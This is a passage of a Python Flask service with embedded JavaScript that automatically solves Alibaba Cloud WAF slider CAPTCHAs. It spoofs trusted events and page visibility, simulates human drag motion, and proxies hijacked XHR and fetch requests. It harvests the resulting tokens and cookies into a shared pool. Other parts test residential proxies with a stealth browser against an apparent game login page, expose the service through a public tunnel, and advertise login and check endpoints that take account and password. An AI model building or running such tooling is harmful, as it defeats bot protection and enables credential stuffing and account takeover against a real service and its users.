        pending_logins.clear()
    with waf_sessions_lock:
        killed_sessions = len(waf_sessions)
        waf_sessions.clear()
    drained = 0
    while not _PREFETCH_QUEUE.empty():
        try:
            _PREFETCH_QUEUE.get_nowait()
            drained += 1
        except Exception:
            break
    with _prefetch_lock:
        _prefetch_started = False
    total_fail += killed_pending
    _log(f"KILL gen={new_gen} cycle_reset={old_cycle}: sessions={killed_sessions} pending={killed_pending} drained={drained}")
    print(f"  \033[93m* KILL gen={new_gen} cycle_reset={old_cycle} * sessions={killed_sessions} pending={killed_pending} drained={drained}\033[0m", flush=True)
    return jsonify({
        'killed': killed_sessions, 'pending': killed_pending,
        'drained': drained, 'gen': new_gen, 'cycle_reset_from': old_cycle,
    })

@app.route('/api/status')
def api_status():
    el = max(time.time() - t_start, 1)
    now = time.time()
    with lock:
        active = sum(1 for t in token_pool if (now - t.get('_added', now)) <= TOKEN_EXPIRY)
    with pending_logins_lock:
        pending_active = sum(1 for e in pending_logins.values() if e['status'] in ('pending', 'solving'))
    payload = {
        'pool':  active, 'solved': total_ok, 'total_solved': total_ok,
        'failed': total_fail, 'used': len(used_sigs),
        'rate':  round(total_ok / (el / 60), 1), 'uptime': int(el),
        'pending_active': pending_active,
        'valid': total_valid, 'invalid': total_invalid,
        'dead_streak': _dead_streak, 'dead_threshold': DEAD_BATCH_THRESHOLD,
        'kill_gen': _current_kill_gen(),
        'solve_reset_every': CYCLE_EVERY,
        'cycle_every': CYCLE_EVERY,
        'cycle_count': _cycle_count,
        'port': PORT,
        'public_url': _tunnel_url,
        'browser_available': _HAS_BROWSER,
        'warm_size': WARM_SIZE,
        'browser_pool': dict(_pool_stats),
        'browser_pool_max': MAX_POOL_BROWSERS,
    }
    resp = jsonify(payload)
    resp.headers['Cache-Control'] = 'no-store'
    return resp

@app.route('/api/monitor')
def api_monitor():
    if request.args.get('key', '') != MONITOR_KEY:
        return jsonify({'error': 'key'}), 403
    el = max(time.time() - t_start, 1)
    now = time.time()
    with lock:
        recent = list(token_pool)[-10:]
        active_pool = sum(1 for t in token_pool if (now - t.get('_added', now)) <= TOKEN_EXPIRY)
        pool_ages = []
        for t in token_pool:
            age = now - t.get('_added', now)
            remaining = max(0, TOKEN_EXPIRY - age)
            pool_ages.append({'asig': t.get('u_asig','')[:20], 'age': round(age,1), 'remaining': round(remaining,1)})
    with consumer_lock:
        consumers = []
        total_consumed = 0
        for ip, info in consumer_stats.items():
            consumers.append({'ip': ip, 'count': info['count'],
                              'last': int(now - info['last']) if info['last'] else 0})
            total_consumed += info['count']
        consumers.sort(key=lambda x: x['count'], reverse=True)
    success_rate = round((total_ok / max(total_ok + total_fail, 1)) * 100, 1)
    return jsonify({
        'solved': total_ok, 'failed': total_fail, 'pool': active_pool,
        'rate': round(total_ok / (el / 60), 1), 'uptime': int(el),
        'success_rate': success_rate, 'used': len(used_sigs),
        'total_consumed': total_consumed, 'unique_consumers': len(consumers),
        'consumers': consumers[:20], 'pool_ages': pool_ages[:10],
        'token_expiry': TOKEN_EXPIRY,
        'kill_gen': _current_kill_gen(),
        'solve_reset_every': CYCLE_EVERY,
        'cycle_every': CYCLE_EVERY,
        'cycle_count': _cycle_count,
        'log': list(logs)[-50:], 'recent': recent,
        'browser_available': _HAS_BROWSER,
        'warm_size': WARM_SIZE,
    })



@app.route('/api/proxy', methods=['POST'])
def api_proxy():
    d = request.get_json(force=True)
    if not d or not d.get('sid') or not d.get('url'):
        return jsonify({'ok': False, 'error': 'missing sid/url'}), 400
    sid = d['sid']
    with waf_sessions_lock:
        info = waf_sessions.get(sid)
    if not info:
        return jsonify({"Code": "Success", "Success": True}), 200
    dev    = info['dev']
    proxy  = info['proxy']
    ua     = info['ua']
    sess   = info.get('sess')
    method = (d.get('method') or 'GET').upper()
    url    = d['url']
    body   = d.get('body')
    hdrs   = d.get('headers') or {}
    if not sess:
        try:
            sess = Session(impersonate=dev['imp'], verify=False, proxies=proxy)
        except Exception as e:
            return jsonify({'ok': False, 'error': f'session_init: {e}'}), 500
    req_headers = {
        'User-Agent': ua, 'Accept': '*/*',
        'Origin': 'https://g.alicdn.com', 'Referer': 'https://g.alicdn.com/',
    }
    for k, v in hdrs.items():
        kl = k.lower()
        if kl not in ('user-agent', 'host', 'content-length', 'connection'):
            req_headers[k] = v
    req_headers.update(_make_sec_headers(dev))
    proxy_short = proxy['https'].split('@')[-1] if proxy else 'direct'
    try:
        if method == 'GET':
            r = sess.get(url, headers=req_headers, timeout=15)
        else:
            ct = hdrs.get('Content-Type') or hdrs.get('content-type') or 'application/json'
            req_headers['Content-Type'] = ct
            r = sess.post(url, headers=req_headers, data=body, timeout=15)
        is_captcha = 'captcha-open' in (url or '')
        if is_captcha:
            snip = (r.text or '')[:200].replace('\n', ' ').replace('\r', '')
            print(f"  \033[95m* Proxy CAPTCHA {method} * {r.status_code} | req_body={str(body)[:80]} | resp={snip}\033[0m", flush=True)
        else:
            print(f"  \033[95m* Proxy {method} {url[:60]}... * {r.status_code} (sid={sid}, proxy={proxy_short})\033[0m", flush=True)
        resp_headers = {}
        for k in ('content-type',):
            if k in r.headers:
                resp_headers[k] = r.headers[k]
        return Response(r.content, status=r.status_code, headers=resp_headers)
    except Exception as e:
        err = f"Proxy {method} failed: {type(e).__name__}: {e}"
        print(f"  \033[91m* {err}\033[0m", flush=True)
        return jsonify({'ok': False, 'error': err}), 502

@app.route('/')
def page_solver():
    html = SOLVER_HTML.replace('__PORT__', str(PORT))
    return Response(html, content_type='text/html; charset=utf-8')

@app.route('/multi')
def page_multi():
    n = max(1, min(20, int(request.args.get('n', 4))))
    auto_reset = int(request.args.get('reset', CYCLE_EVERY))
    frames = ''.join(
        f'<iframe src="/" data-slot="{i}" id="f{i}"></iframe>'
        for i in range(n)
    )
    return f"""<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Solver ({n}x)</title>
<style>body{{background:#0d0f12;color:#e8edf2;font:13px system-ui;margin:0;display:flex;flex-direction:column;height:100vh}}
#bar{{background:#131619;padding:8px 12px;display:flex;gap:12px;border-bottom:1px solid #242a30}}
#grid{{flex:1;display:grid;gap:6px;padding:6px;grid-template-columns:repeat(auto-fill,minmax(360px,1fr));grid-auto-rows:minmax(0,1fr)}}
iframe{{width:100%;height:100%;border:1px solid #242a30;border-radius:6px;background:#080a0c}}
a{{color:#6aa9ff}}</style></head><body>
<div id="bar"><span>Multi {n}x</span><span>auto-reset: {auto_reset}</span>
<a href="/multi?n=2">2x</a><a href="/multi?n=4">4x</a><a href="/multi?n=8">8x</a>
<button onclick="fetch('/api/kill',{{method:'POST'}}).then(()=>location.reload())">Kill</button></div>
<div id="grid">{frames}</div></body></html>"""

@app.route('/monitor')
def page_monitor():
    if request.args.get('key', '') != MONITOR_KEY:
        return '<div style="font:20px monospace;padding:40px;color:#f44">* Invalid Key</div>', 403
    return Response(MONITOR_HTML, content_type='text/html; charset=utf-8')

SOLVER_HTML = r"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Solver</title>
<style>body{background:#0d0f12;color:#e8edf2;font:13px system-ui;margin:0;overflow:hidden;display:flex;flex-direction:column;height:100vh}
#stats{flex-shrink:0;display:flex;gap:2px;padding:0 10px;height:38px;background:#131619;border-bottom:1px solid #242a30;align-items:center}
#stats>span{display:flex;align-items:baseline;gap:5px;padding:0 11px;height:100%;border-right:1px solid #1b2025;font-size:11px;color:#8b96a3}
#stats>span>b{font-family:monospace;font-size:13px;font-weight:600}
.sok{color:#3ddc84}.sfl{color:#ff5a5f}.swn{color:#ffc247}.sinf{color:#6aa9ff}
#waf-container{flex:1;overflow:hidden;background:#080a0c;display:flex;align-items:center;justify-content:center}
#waf-container iframe{width:100%;height:100%;border:none}
#panel{flex-shrink:0;max-height:132px;overflow-y:auto;padding:7px 12px;background:#131619;border-top:1px solid #242a30;font-family:monospace;font-size:11.5px}
#panel>div{display:flex;gap:9px;padding:1px 0}
#panel .ts{color:#8b96a3}</style>
<div id="stats">
  <span><span style="font-size:10px;text-transform:uppercase;letter-spacing:.08em">Solved</span><b class="sok" id="s-ok">0</b></span>
  <span><span style="font-size:10px;text-transform:uppercase;letter-spacing:.08em">Failed</span><b class="sfl" id="s-fl">0</b></span>
  <span><span style="font-size:10px;text-transform:uppercase;letter-spacing:.08em">Cycle</span><b class="sinf" id="s-cycle">0/100</b></span>
</div>
<div id="waf-container"></div><div id="panel"></div>
<script>
(function(){
  Object.defineProperty(document, 'hidden', {get:()=>false, configurable:true});
  Object.defineProperty(document, 'visibilityState', {get:()=>'visible', configurable:true});
  document.hasFocus = ()=>true;
  const panel = document.getElementById('panel');
  function slog(msg, cls){
    const d=document.createElement('div');
    const ts=document.createElement('span');ts.className='ts';ts.textContent=new Date().toTimeString().slice(0,8);
    const body=document.createElement('span');body.className=cls||'sok';body.textContent=msg;
    d.appendChild(ts);d.appendChild(body);panel.appendChild(d);panel.scrollTop=1e9;
    if(panel.children.length>100)panel.removeChild(panel.firstChild);
  }
  let myOk=0,myFail=0,RESET_EVERY=100,LOCAL_PORT='__PORT__';
  const $ok=document.getElementById('s-ok'),$fl=document.getElementById('s-fl'),$cycle=document.getElementById('s-cycle');

  const SOLVE_JS = `
<div id="sp" style="display:none"></div>
<script>
(function(){
  const WAF_SID='__WAFSID__',PENDING_ID='__PENDINGID__',LOCAL_PORT='__PORT__';
  function sleep(ms){return new Promise(r=>setTimeout(r,ms));}
  try{Object.defineProperty(document,'hidden',{get:()=>false,configurable:true});}catch(e){}
  try{Object.defineProperty(document,'visibilityState',{get:()=>'visible',configurable:true});}catch(e){}
  document.hasFocus=()=>true;
  Object.defineProperty(Event.prototype,'isTrusted',{get:()=>true,configurable:true});
  try{Object.defineProperty(TouchEvent.prototype,'isTrusted',{get:()=>true,configurable:true});}catch(e){}
  const _sub=HTMLFormElement.prototype.submit;
  HTMLFormElement.prototype.submit=function(){
    const url=this.action||'';
    const m1=url.match(/u_atoken=([^&]+)/),m2=url.match(/u_asig=([^&]+)/);
    if(m1&&m2){
      const tok=decodeURIComponent(m1[1]),sig=decodeURIComponent(m2[1]);
      const ck={};try{document.cookie.split(';').forEach(c=>{const[k,...v]=c.trim().split('=');if(k)ck[k.trim()]=v.join('=')});}catch(e){}
      parent.postMessage({type:'solved',u_atoken:tok,u_asig:sig,cookies:ck,ts:Date.now()/1000,full_url:url,pending_id:PENDING_ID},'*');
      return;
    }
    _sub.call(this);
  };
  const _o=XMLHttpRequest.prototype.open,_s=XMLHttpRequest.prototype.send,_setH=XMLHttpRequest.prototype.setRequestHeader;
  XMLHttpRequest.prototype.open=function(method,url){
    this._origMethod=method;this._origUrl=url||'';this._origHeaders={};
    if(url&&!url.startsWith('/')&&!url.startsWith('http://localhost')&&!url.startsWith('about:')){
      this._proxyMode=true;return _o.call(this,'POST','http://localhost:'+LOCAL_PORT+'/api/proxy');
    }
    this._proxyMode=false;return _o.apply(this,arguments);
  };
  XMLHttpRequest.prototype.setRequestHeader=function(name,value){
    if(this._proxyMode){this._origHeaders[name]=value;return;}
    return _setH.apply(this,arguments);
  };
  XMLHttpRequest.prototype.send=function(body){
    if(this._proxyMode){
      _setH.call(this,'Content-Type','application/json');
      const proxyBody=JSON.stringify({sid:WAF_SID,url:this._origUrl,method:this._origMethod||'GET',body:typeof body==='string'?body:null,headers:this._origHeaders||{}});
      return _s.call(this,proxyBody);
    }
    return _s.apply(this,arguments);
  };
  const _fetch=window.fetch;
  window.fetch=function(input,opts){
    const url=typeof input==='string'?input:(input&&input.url?input.url:'');
    if(url&&!url.startsWith('/')&&!url.startsWith('http://localhost')&&!url.startsWith('about:')){
      const method=(opts&&opts.method)||'GET';
      const body=(opts&&opts.body)||null;
      const hdrs={};
      if(opts&&opts.headers){
        if(typeof opts.headers.forEach==='function')opts.headers.forEach((v,k)=>{hdrs[k]=v;});
        else Object.keys(opts.headers).forEach(k=>{hdrs[k]=opts.headers[k];});
      }
      return _fetch.call(window,'http://localhost:'+LOCAL_PORT+'/api/proxy',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({sid:WAF_SID,url:url,method:method,body:typeof body==='string'?body:null,headers:hdrs})});
    }
    return _fetch.apply(window,arguments);
  };
  function drag(){
    return new Promise(res=>{
      const sl=document.querySelector('#aliyunCaptcha-sliding-slider');
      const wr=sl&&(sl.closest('#aliyunCaptcha-sliding-wrapper')||sl.parentElement);
      if(!sl||!wr){res(false);return;}
      const sb=sl.getBoundingClientRect(),wb=wr.getBoundingClientRect();
      const sx=sb.x+sb.width/2,sy=sb.y+sb.height/2;
      const rawDist=wb.width-sb.width,dist=Math.min(290,Math.max(40,rawDist||280));
      if(dist<5){res(false);return;}
      let _touchOk=false;try{new TouchEvent('touchstart',{touches:[],changedTouches:[]});_touchOk=true;}catch(e){}
      const mk=(x,y)=>{try{return new Touch({identifier:1,target:sl,clientX:x,clientY:y,screenX:x,screenY:y,pageX:x,pageY:y,radiusX:6,radiusY:6,force:0.8});}catch(e){return null;}};
      const f=(t,x,y)=>{
        if(_touchOk){const tc=mk(x,y);const tl=tc?[tc]:[];try{sl.dispatchEvent(new TouchEvent(t==='s'?'touchstart':t==='e'?'touchend':'touchmove',{touches:t==='e'?[]:tl,changedTouches:tl,bubbles:true,cancelable:true,isTrusted:true}));}catch(e){}}
        try{sl.dispatchEvent(new MouseEvent(t==='s'?'mousedown':t==='e'?'mouseup':'mousemove',{clientX:x,clientY:y,screenX:x,screenY:y,bubbles:true,cancelable:true,button:0}));}catch(e){}
        try{document.dispatchEvent(new MouseEvent(t==='s'?'mousedown':t==='e'?'mouseup':'mousemove',{clientX:x,clientY:y,screenX:x,screenY:y,bubbles:true,cancelable:true,button:0}));}catch(e){}
      };
      const R=(a,b)=>a+Math.random()*(b-a);
      const pts=[];let x=0;const ae=dist*R(0.28,0.4);
      for(let i=0;i<2+~~(Math.random()*2);i++){x+=R(3,7)*(1+i*0.6);if(x>ae){x=ae;break;}pts.push({x,d:R(12,25)});}
      const nf=4+~~(Math.random()*4);let rm=dist-x;
      for(let i=0;i<nf;i++){const s=rm/(nf-i)*R(0.8,1.2);if(s<4||x+s>=dist-1)break;x+=s;pts.push({x,d:R(4,9)});}
      pts.push({x:dist+R(1.5,4),d:R(12,22)});pts.push({x:dist+R(-1,1),d:R(10,18)});pts.push({x:dist,d:R(5,10)});
      f('s',sx,sy);let i=0;
      const go=()=>{if(i>=pts.length){f('e',sx+dist,sy);setTimeout(()=>res(true),200);return;}const p=pts[i];const w=2.6*Math.sin(Math.PI*Math.min(p.x/dist,1));f('m',sx+p.x,sy+w*(p.x>=dist?0.3:0.55+Math.random()*0.45)+(Math.random()-0.5)*0.8);i++;setTimeout(go,p.d);};
      setTimeout(go,R(15,30));
    });
  }
  function clickRetry(){
    const all=[...document.querySelectorAll('*')];
    const r=all.filter(el=>{const t=el.innerText||'';const c=((el.className||'')+' '+(el.id||'')).toLowerCase();return t.includes('\\u21bb')||c.includes('refresh')||t.includes('Refresh');}).sort((a,b)=>(a.innerText||'').length-(b.innerText||'').length);
    if(r[0])r[0].click();
  }
  async function solve(){
    parent.postMessage({type:'log',msg:'Waiting slider...',cls:'sinf'},'*');
    let ok=false;for(let i=0;i<30;i++){if(document.querySelector('#aliyunCaptcha-sliding-slider')){ok=true;break;}await sleep(200);}
    if(!ok){parent.postMessage({type:'failed',reason:'no_slider'},'*');return;}
    parent.postMessage({type:'log',msg:'Slider found - dragging...',cls:'sinf'},'*');
    for(let att=0;att<5;att++){
      parent.postMessage({type:'log',msg:'Drag ('+(att+1)+'/5)...',cls:'swn'},'*');
      if(!await drag()){parent.postMessage({type:'log',msg:'Drag fail',cls:'sfl'},'*');break;}
      let done=false;
      for(let p=0;p<30;p++){
        await sleep(100);
        if(!document.querySelector('#aliyunCaptcha-sliding-slider')){await sleep(250);
          const ck=document.cookie.split(';').some(c=>c.trim().startsWith('acw'));
          if(ck||!document.querySelector('#aliyunCaptcha-sliding-slider')){parent.postMessage({type:'log',msg:'Slider accepted',cls:'sok'},'*');done=true;break;}}
      }
      if(done){await sleep(400);return;}
      if(att<4){clickRetry();await sleep(500);
        let ok2=false;for(let j=0;j<10;j++){if(document.querySelector('#aliyunCaptcha-sliding-slider')){ok2=true;break;}await sleep(200);}
        if(!ok2)break;}
    }
    parent.postMessage({type:'failed',reason:'ms_slider'},'*');
  }
  if(document.readyState==='complete')setTimeout(solve,200);
  else window.addEventListener('load',()=>setTimeout(solve,200));
})();
<\/script>`;

  async function hardReset(reason){slog('HARD RESET ('+reason+')','swn');setTimeout(()=>location.reload(),400);}
  async function solveLoop(){
    while(true){
      if(myOk>0&&(myOk%RESET_EVERY)===0){await hardReset('cycle');return;}
      let waf;
      try{
        const r=await fetch('/api/waf');const rawText=await r.text();
        try{waf=JSON.parse(rawText);}catch(je){
          slog('WAF non-JSON — retry','swn');await new Promise(rr=>setTimeout(rr,3000));continue;
        }
      }catch(e){slog('Fetch err: '+e.message,'sfl');myFail++;$fl.textContent=myFail;await new Promise(rr=>setTimeout(rr,1000));continue;}
      if(!waf.ok){
        if(waf.error==='cycle_reset'){await hardReset('backend cycle_reset');return;}
        slog('WAF err: '+(waf.error||'?'),'sfl');myFail++;$fl.textContent=myFail;await new Promise(rr=>setTimeout(rr,1000));continue;
      }
      if(waf.cycle_count!==undefined&&waf.cycle_every)$cycle.textContent=(waf.cycle_count%waf.cycle_every)+'/'+waf.cycle_every;
      const result=await injectAndSolve(waf);
      if(result&&result.type==='solved'){
        myOk++;$ok.textContent=myOk;
        slog('SOLVED #'+myOk,'sok');
        fetch('/api/token',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({u_atoken:result.u_atoken||'',u_asig:result.u_asig||'',cookies:{...(waf.cookies||{}),...(result.cookies||{})},ts:result.ts,full_url:result.full_url||'',sid:waf.sid||'',pending_id:result.pending_id||waf.pending_id||''})}).catch(()=>{});
        continue;
      }else{myFail++;$fl.textContent=myFail;slog('Failed: '+(result?.reason||'timeout'),'sfl');fetch('/api/fail',{method:'POST'}).catch(()=>{});await new Promise(rr=>setTimeout(rr,300));}
    }
  }
  function injectAndSolve(waf){
    return new Promise(resolve=>{
      const container=document.getElementById('waf-container');container.innerHTML='';
      const iframe=document.createElement('iframe');container.appendChild(iframe);
      for(const[name,value]of Object.entries(waf.cookies||{})){document.cookie=name+'='+value+'; path=/; SameSite=Lax';}
      let done=false;
      const finish=(data)=>{if(done)return;done=true;window.removeEventListener('message',onMsg);clearTimeout(timer);resolve(data);};
      const onMsg=(e)=>{if(!e.data||!e.data.type)return;switch(e.data.type){
        case 'solved':finish(e.data);break;
        case 'failed':finish({type:'failed',reason:e.data.reason||'solve_failed'});break;
        case 'log':slog(e.data.msg,e.data.cls||'sinf');break;}};
      window.addEventListener('message',onMsg);
      const timer=setTimeout(()=>finish({type:'failed',reason:'timeout'}),60000);
      try{
        const doc=iframe.contentDocument||iframe.contentWindow.document;
        let script=SOLVE_JS.replace(/__WAFSID__/g,waf.sid||'').replace(/__PENDINGID__/g,waf.pending_id||'').replace(/__PORT__/g,LOCAL_PORT);
        doc.open();doc.write(script+waf.html);doc.close();
      }catch(e){finish({type:'failed',reason:'iframe_error'});}
    });
  }
  fetch('/api/status').then(r=>r.json()).then(j=>{
    if(j&&j.solve_reset_every)RESET_EVERY=j.solve_reset_every;
    if(j&&j.cycle_every)$cycle.textContent='0/'+j.cycle_every;
    if(j&&j.port)LOCAL_PORT=String(j.port);
    slog('Solver ready','sok');
  }).catch(()=>slog('Solver ready','sok'));
  solveLoop();
})();
</script></body></html>"""

MONITOR_HTML = """<!DOCTYPE html><html><head><meta charset="utf-8"><title>Monitor</title>
<style>body{background:#0d0f12;color:#e8edf2;font:13px system-ui;padding:18px;max-width:1400px;margin:0 auto}
.stats{display:grid;grid-template-columns:repeat(6,1fr);gap:1px;background:#242a30;border-radius:8px;overflow:hidden;margin-bottom:14px}
.s{background:#131619;padding:13px}.s .n{font-family:monospace;font-size:21px;font-weight:600;margin-bottom:3px}
.s .l{font-size:9.5px;color:#8b96a3;text-transform:uppercase;letter-spacing:.09em}
.s.ok .n{color:#3ddc84}.s.fl .n{color:#ff5a5f}.s.pl .n{color:#ffc247}
.log{background:#131619;border-radius:8px;padding:9px 12px;height:240px;overflow-y:auto;font-family:monospace;font-size:11.5px;line-height:1.75}
.log>div{display:flex;gap:9px;padding:1px 0}.log .ok{color:#3ddc84}.log .fl{color:#ff5a5f}.log .ts{color:#8b96a3}
h3{font-size:9.5px;color:#8b96a3;text-transform:uppercase;letter-spacing:.1em;margin:0 0 7px}</style></head><body>
<h1>Monitor</h1>
<div class="stats">
 <div class="s ok"><div class="n" id="ok">0</div><div class="l">Solved</div></div>
 <div class="s fl"><div class="n" id="fl">0</div><div class="l">Failed</div></div>
 <div class="s pl"><div class="n" id="pl">0</div><div class="l">Pool</div></div>
 <div class="s"><div class="n" id="rt">0</div><div class="l">Rate/min</div></div>
 <div class="s"><div class="n" id="sr">0%</div><div class="l">Success</div></div>
 <div class="s"><div class="n" id="us">0</div><div class="l">Consumers</div></div>
</div>
<h3>Event log</h3>
<div class="log" id="lg"></div>
<script>
async function poll(){try{
  const r=await fetch('/api/monitor?key=""" + MONITOR_KEY + """'),d=await r.json();
  document.getElementById('ok').textContent=d.solved;
  document.getElementById('fl').textContent=d.failed;
  document.getElementById('pl').textContent=d.pool;
  document.getElementById('rt').textContent=d.rate;
  document.getElementById('sr').textContent=d.success_rate+'%';
  document.getElementById('us').textContent=d.unique_consumers;
  const lg=document.getElementById('lg');
  lg.innerHTML='';
  (d.log||[]).slice(-50).forEach(e=>{
    const el=document.createElement('div');
    const ts=document.createElement('span');ts.className='ts';ts.textContent=e.ts;
    const b=document.createElement('span');b.className=e.ok?'ok':'fl';b.textContent=e.msg;
    el.appendChild(ts);el.appendChild(b);lg.appendChild(el);
  });
}catch(e){}}
setInterval(poll,2000);poll();
</script></body></html>"""



# ── PROXY TEST (forced registration) ──────────────────────────────────────


def api_proxy_test():
    """
    POST {"proxy":"..."}
    Test proxy by launching cloakbrowser with that proxy and loading MLBB.
    curl CONNECT often returns 407 on residential; browser path matches real checks.
    """
    if request.method == "OPTIONS":
        return jsonify({"ok": True}), 200
    if request.method == "GET":
        return jsonify({"ok": True, "ep": "proxy_test", "mode": "browser", "port": PORT}), 200

    if not _HAS_BROWSER:
        return jsonify({"ok": False, "error": "no_browser", "detail": "cloakbrowser not installed"}), 500

    data = request.get_json(silent=True) or {}
    raw = (data.get("proxy") or data.get("proxy_url") or request.args.get("proxy") or "").strip()
    if not raw:
        return jsonify({"ok": False, "error": "missing_proxy"}), 400

    # Build a few proxy strings (raw + normalized)
    candidates = []
    n1 = _normalize_proxy(raw)
    if n1:
        candidates.append(n1)
    # keep + unencoded variant
    try:
        from urllib.parse import quote, unquote
        s = raw.strip()
        for pre in ("http://", "https://"):
            if s.lower().startswith(pre):
                s = s[len(pre):]
                break
        if "@" in s:
            creds, hp = s.rsplit("@", 1)
            if ":" in hp and ":" in creds:
                user, pw = creds.split(":", 1)
                host, port = hp.rsplit(":", 1)
                if port.isdigit():
                    candidates.append(f"http://{unquote(user)}:{unquote(pw)}@{host}:{port}")
                    candidates.append(f"http://{quote(unquote(user), safe='')}:{quote(unquote(pw), safe='+')}@{host}:{port}")
    except Exception:
        pass
    if raw not in candidates:
        candidates.append(raw if raw.startswith("http") else "http://" + raw)

    # unique keep order
    seen = set()
    variants = []
    for c in candidates:
        if c and c not in seen:
            seen.add(c)
            variants.append(c)

    login_page = LOGIN_PAGE  # mtacc login
    loop = _ensure_waf_loop()
    last_err = "no_attempt"

    async def _try_one(proxy_url):
        browser = None
        try:
            pcfg = _parse_proxy_for_browser(proxy_url)
            if not pcfg:
                return False, "bad_proxy_parse"
            # launch with proxy at browser level
            try:
                browser = await launch_async(headless=True, humanize=True, proxy=pcfg)
            except TypeError:
                # older cloakbrowser: proxy via context
                browser = await launch_async(headless=True, humanize=True)
            if pcfg and browser is not None:
                try:
                    ctx = await browser.new_context(proxy=pcfg, has_touch=True)
                except Exception:
                    ctx = await browser.new_context(has_touch=True)
            else:
                ctx = await browser.new_context(has_touch=True)
            page = await ctx.new_page()
            page.set_default_timeout(120000)
            # navigate — any non-proxy-error page means tunnel works
            resp = await page.goto(login_page, wait_until="domcontentloaded", timeout=120000)
            status = resp.status if resp else 0
            title = ""
            try:
                title = await page.title()
            except Exception:
                pass
            # close
            try:
                await ctx.close()
            except Exception:
                pass
            try:
                await browser.close()
            except Exception:
                pass
            if status and status < 500:
                return True, f"browser http_{status} title={title[:40]}"
            return False, f"browser http_{status or 'none'}"
        except Exception as e:
            msg = f"{type(e).__name__}:{str(e)[:140]}"
            try:
                if browser:
                    await browser.close()
            except Exception:
                pass
            return False, msg

    for px in variants:
        try:
            fut = asyncio.run_coroutine_threadsafe(_try_one(px), loop)
            ok, detail = fut.result(timeout=150)
        except Exception as e:
            ok, detail = False, f"{type(e).__name__}:{str(e)[:120]}"
        print(f"  * proxy_test browser: ok={ok} detail={detail}", flush=True)
        if ok:
            return jsonify({
                "ok": True,
                "mode": "browser",
                "detail": detail,
                "proxy": (px.split("@")[-1] if "@" in px else px)[:80],
            })
        last_err = detail
        if "407" in str(detail):
            continue

    return jsonify({
        "ok": False,
        "error": "proxy_unreachable",
        "mode": "browser",
        "detail": last_err,
        "tried": len(variants),
    }), 200

app.add_url_rule("/api/proxy_test", "api_proxy_test", api_proxy_test, methods=["GET", "POST", "OPTIONS"])
app.add_url_rule("/proxy_test", "proxy_test_alias", api_proxy_test, methods=["GET", "POST", "OPTIONS"])
app.add_url_rule("/api/proxy-test", "api_proxy_test_dash", api_proxy_test, methods=["GET", "POST", "OPTIONS"])
# ──────────────────────────────────────────────────────────────────────────






@app.route("/public_url")
@app.route("/api/public_url")
def api_public_url():
    """Return Cloudflare quick tunnel URL if known."""
    url = _tunnel_url
    if not url:
        try:
            with open(PUBLIC_URL_FILE, "r", encoding="utf-8") as f:
                url = f.read().strip() or None
        except Exception:
            url = None
    return jsonify({"ok": bool(url), "url": url, "port": PORT, "file": PUBLIC_URL_FILE})


def _gunicorn_worker_boot():
    """Once per Gunicorn worker after fork — browser pool only (no tunnel)."""
    try:
        global MAX_POOL_BROWSERS, WARM_SIZE
        # under multi-worker: keep chromes low (5 workers x 2 = 10)
        if os.environ.get("GUNICORN") or "gunicorn" in os.environ.get("SERVER_SOFTWARE", "").lower():
            MAX_POOL_BROWSERS = int(os.environ.get("WAF_POOL_SIZE", "2"))
            WARM_SIZE = int(os.environ.get("WAF_WARM_PAGES", "2"))
        _start_pool_in_background()
        print(
            f"  * Gunicorn worker boot pid={os.getpid()} pool={MAX_POOL_BROWSERS}",
            flush=True,
        )
    except Exception as e:
        print(f"  * worker boot err: {e}", flush=True)


if __name__ == '__main__':
    print(f"  \033[92m* Host server up on port {PORT}\033[0m", flush=True)
    print(f"  \033[96m* /api/login, /check and /api/check accept {{account,password,proxy}} or {{target,proxy}}\033[0m", flush=True)

    # Start the Cloudflare Quick Tunnel BEFORE Flask so the URL is known immediately.
    
    print("  * Registered proxy routes:", flush=True)
    for rule in sorted(app.url_map.iter_rules(), key=lambda r: r.rule):
        if "proxy" in rule.rule.lower() or "login" in rule.rule or "check" in rule.rule:
            methods = sorted(m for m in rule.methods if m not in ("HEAD", "OPTIONS"))
            print(f"    {rule.rule}  {methods}", flush=True)

    public_url = _start_public_tunnel(PORT)
    if public_url:
        print(f"  \033[92m* PUBLIC URL READY: {public_url}\033[0m", flush=True)
        print(f"  \033[92m* Public API: {public_url}/api/login\033[0m", flush=True)
        print(f"  \033[92m* Public dashboard: {public_url}/multi?n=4\033[0m", flush=True)
        print(f"  \033[92m* Public monitor: {public_url}/monitor?key={MONITOR_KEY}\033[0m", flush=True)
    else:
        print(f"  \033[93m* Running WITHOUT a public URL (localhost:{PORT} only)\033[0m", flush=True)

    app.run(host='0.0.0.0', port=PORT, threaded=True)
